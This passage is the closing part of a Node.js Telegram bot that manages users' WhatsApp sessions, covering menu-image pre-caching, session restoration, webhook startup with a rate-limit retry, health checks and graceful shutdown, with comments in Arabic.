        targets.push(tgUsersList[0]);
    }

    for (const candidate of candidates) {
        for (const targetId of targets) {
            try {
                console.log(`🖼️ [PreCache] Trying ${candidate.name} -> target ${targetId} (${(candidate.buffer.length / 1024).toFixed(1)} KB)...`);
                const msg = await withTimeout(
                    bot.telegram.sendPhoto(targetId, { source: candidate.buffer, filename: candidate.name }),
                    60000,
                    `${candidate.name} preCache timeout`
                );
                const photos = msg.photo || [];
                if (photos.length > 0) {
                    cachedVitaFileId = photos[photos.length - 1].file_id;
                    saveVitaCache(cachedVitaFileId);
                    console.log(`✅ [PreCache] ${candidate.name} cached: ${cachedVitaFileId} (via target ${targetId})`);
                    // حذف الرسالة من المحادثة لتجنب الإزعاج
                    try {
                        await bot.telegram.deleteMessage(targetId, msg.message_id);
                        console.log('🗑️ [PreCache] Cache message deleted.');
                    } catch (e) {}
                    return;
                } else {
                    console.warn(`⚠️ [PreCache] ${candidate.name} sent to ${targetId} but no photo returned`);
                }
            } catch (e) {
                logTelegramError(`PreCache ${candidate.name} -> ${targetId}`, e);
            }
        }
    }

    console.warn('⚠️ [PreCache] All attempts failed. Will retry on first /start by any user.');
}

// ============================================================
// ✅ استعادة الجلسات السابقة + التشغيل + الإغلاق المنظم
// ============================================================
function restoreSavedSessions() {
    try {
        const dirs = fs.readdirSync(SESSIONS_DIR).filter((d) => d.startsWith('session_'));
        for (const dir of dirs) {
            if (Object.keys(activeSockets).length >= MAX_USERS) break;
            const phone = dir.replace('session_', '');
            const credsFile = path.join(SESSIONS_DIR, dir, 'creds.json');
            if (fs.existsSync(credsFile)) {
                const ownerEntry = Object.entries(tgLinks).find(([, p]) => p === phone);
                const ownerTgId = ownerEntry ? Number(ownerEntry[0]) : null;
                console.log(`♻️ استعادة الجلسة المحفوظة للرقم +${phone}`);
                startUserWhatsAppSession(phone, ownerTgId);
            }
        }
    } catch (e) {
        console.error('⚠️ خطأ أثناء استعادة الجلسات:', e.message);
    }
}

// ✅ Keep-Alive (بدون self-ping - استخدم منصة خارجية لـ ping /health)
setInterval(async () => {
    console.log('🔄 Running Keep-Alive cycle...');

    for (const [phone, sock] of Object.entries(activeSockets)) {
        try {
            if (sock && sock.user && sock.user.id) {
                console.log(`[Keep-Alive] Bot is active for +${phone}`);
            }
        } catch (err) {
            console.error(`[Keep-Alive] Error on +${phone}:`, err.message);
        }
    }
}, 10 * 60 * 1000);

app.get('/health', (req, res) => res.status(200).send('OK'));

// ✅ الحل الجذري لمشكلة getMe: التشغيل عبر Webhook
const sleep = (ms) => new Promise(resolve => setTimeout(resolve, ms));
const webhookPath = `/telegraf/${bot.secretPathComponent()}`;

// ✅ الرد فوراً 200 OK على تيليجرام ثم معالجة التحديث في الخلفية
app.use(express.json());
app.post(webhookPath, (req, res) => {
    res.status(200).send('OK');
    setImmediate(() => {
        bot.handleUpdate(req.body).catch((err) =>
            console.error('❌ [Webhook] Processing error:', err.message)
        );
    });
});

const server = app.listen(PORT, '0.0.0.0', async () => {
    console.log(`🌐 Web server running on port ${PORT}`);
    try {
        await sleep(2000);
        await bot.telegram.deleteWebhook({ drop_pending_updates: true });
        await bot.telegram.setWebhook(`${WEBHOOK_URL}${webhookPath}`);
        console.log('🤖 Telegram bot is running via Webhook!');
        restoreSavedSessions();
        // ✅ رفع الصورة مسبقاً في الخلفية
        preCacheMenuImage().catch((e) => console.error('[PreCache] outer error:', e.message));
    } catch (err) {
        if (err.response && err.response.error_code === 429) {
            const retryAfter = err.response.parameters?.retry_after || 1;
            console.error(`❌ فشل تسجيل الويب هوك (429). جاري إعادة المحاولة بعد ${retryAfter} ثانية...`);
            await sleep(retryAfter * 1000);
            try {
                await bot.telegram.setWebhook(`${WEBHOOK_URL}${webhookPath}`);
                console.log('🤖 Telegram bot is running via Webhook after retry!');
                restoreSavedSessions();
                preCacheMenuImage().catch((e) => console.error('[PreCache] outer error:', e.message));
            } catch (retryErr) {
                console.error('❌ فشل تسجيل الويب هوك بعد إعادة المحاولة:', retryErr.message);
            }
        } else {
            console.error('❌ Bot launch failed:', err.message);
        }
    }
});

async function gracefulShutdown(signal) {
    console.log(`\n🛑 استلام إشارة ${signal}، جاري إغلاق الجلسات بنظافة...`);
    for (const timer of Object.values(pendingLinks)) {
        clearTimeout(timer);
    }
    for (const phone of Object.keys(activeSockets)) {
        await closeSocketSafely(phone);
    }
    try {
        bot.stop(signal);
    } catch (e) {}
    server.close(() => process.exit(0));
}

process.once('SIGINT', () => gracefulShutdown('SIGINT'));
process.once('SIGTERM', () => gracefulShutdown('SIGTERM'));
